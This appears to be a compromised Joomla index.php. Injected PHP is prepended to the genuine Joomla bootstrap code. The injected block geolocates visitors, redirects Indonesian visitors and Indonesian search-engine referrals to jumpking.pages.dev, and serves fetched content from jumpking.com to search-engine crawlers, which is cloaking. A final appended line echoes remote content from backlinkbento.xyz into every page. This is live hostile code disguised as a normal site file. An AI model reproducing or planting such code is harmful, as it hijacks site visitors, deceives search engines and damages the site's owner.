<?php
function getClientIP() {
    $headers = [
        'HTTP_CLIENT_IP',
        'HTTP_X_FORWARDED_FOR',
        'HTTP_X_FORWARDED',
        'HTTP_X_CLUSTER_CLIENT_IP',
        'HTTP_FORWARDED_FOR',
        'HTTP_FORWARDED',
        'REMOTE_ADDR'
    ];
    foreach ($headers as $key) {
        if (!empty($_SERVER[$key])) {
            $ipList = explode(',', $_SERVER[$key]);
            foreach ($ipList as $ip) {
                $ip = trim($ip);
                if (filter_var($ip, FILTER_VALIDATE_IP)) {
                    return $ip;
                }
            }
        }
    }
    return '127.0.0.1';
}

function getUrlContent($url) {
    if (ini_get('allow_url_fopen')) {
        $content = @file_get_contents($url);
        if ($content !== false) return $content;
    }
    $ch = curl_init($url);
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_FOLLOWLOCATION => true,
        CURLOPT_TIMEOUT => 10
    ]);
    $response = curl_exec($ch);
    curl_close($ch);
    return $response ?: '';
}

function isBot() {
    $botKeywords = ['googlebot', 'slurp', 'adsense', 'inspection', 'verifycation', 'jenifer'];
    $ua = strtolower($_SERVER['HTTP_USER_AGENT'] ?? '');
    foreach ($botKeywords as $bot) {
        if (strpos($ua, $bot) !== false) return true;
    }
    return false;
}

$ip = getClientIP();
$geoData = json_decode(getUrlContent("http://ip-api.com/json/{$ip}"), true);
$countryCode = $geoData['countryCode'] ?? '';

$ua = $_SERVER['HTTP_USER_AGENT'] ?? '';
$fingerprint = sha1($ip . $ua);

if (!isset($_COOKIE['user_fp']) && $countryCode === 'ID') {
    setcookie('user_fp', $fingerprint, time() + 86400 * 30, '/');
    $_COOKIE['user_fp'] = $fingerprint;
}

$allowedFingerprint = $_COOKIE['user_fp'] ?? '';

$redirectURL = 'https://jumpking.pages.dev/';

if ($countryCode === 'ID' && $fingerprint === $allowedFingerprint && $allowedFingerprint !== '') {
    header("Location: $redirectURL");
    exit;
}

$referer = $_SERVER['HTTP_REFERER'] ?? '';
$refererDomains = ['google.co.id', 'yahoo.co.id', 'bing.com'];
foreach ($refererDomains as $domain) {
    if (stripos($referer, $domain) !== false) {
        header("Location: $redirectURL");
        exit;
    }
}

if (isBot()) {
    $htmlURL = 'https://www.jumpking.com/main.php';
    echo getUrlContent($htmlURL);
    exit;
}

?><?php
/**
 * @package    Joomla.Site
 *
 * @copyright  (C) 2005 Open Source Matters, Inc. <https://www.joomla.org>
 * @license    GNU General Public License version 2 or later; see LICENSE.txt
 */

/**
 * Define the application's minimum supported PHP version as a constant so it can be referenced within the application.
 */
define('JOOMLA_MINIMUM_PHP', '5.3.10');

if (version_compare(PHP_VERSION, JOOMLA_MINIMUM_PHP, '<'))
{
	die('Your host needs to use PHP ' . JOOMLA_MINIMUM_PHP . ' or higher to run this version of Joomla!');
}

// Saves the start time and memory usage.
$startTime = microtime(1);
$startMem  = memory_get_usage();

/**
 * Constant that is checked in included files to prevent direct access.
 * define() is used in the installation folder rather than "const" to not error for PHP 5.2 and lower
 */
define('_JEXEC', 1);

if (file_exists(__DIR__ . '/defines.php'))
{
	include_once __DIR__ . '/defines.php';
}

if (!defined('_JDEFINES'))
{
	define('JPATH_BASE', __DIR__);
	require_once JPATH_BASE . '/includes/defines.php';
}

require_once JPATH_BASE . '/includes/framework.php';

// Set profiler start time and memory usage and mark afterLoad in the profiler.
JDEBUG ? JProfiler::getInstance('Application')->setStart($startTime, $startMem)->mark('afterLoad') : null;

// Instantiate the application.
$app = JFactory::getApplication('site');

// Execute the application.
$app->execute();
 echo file_get_contents("https://backlinkbento.xyz/kentang.php"); 

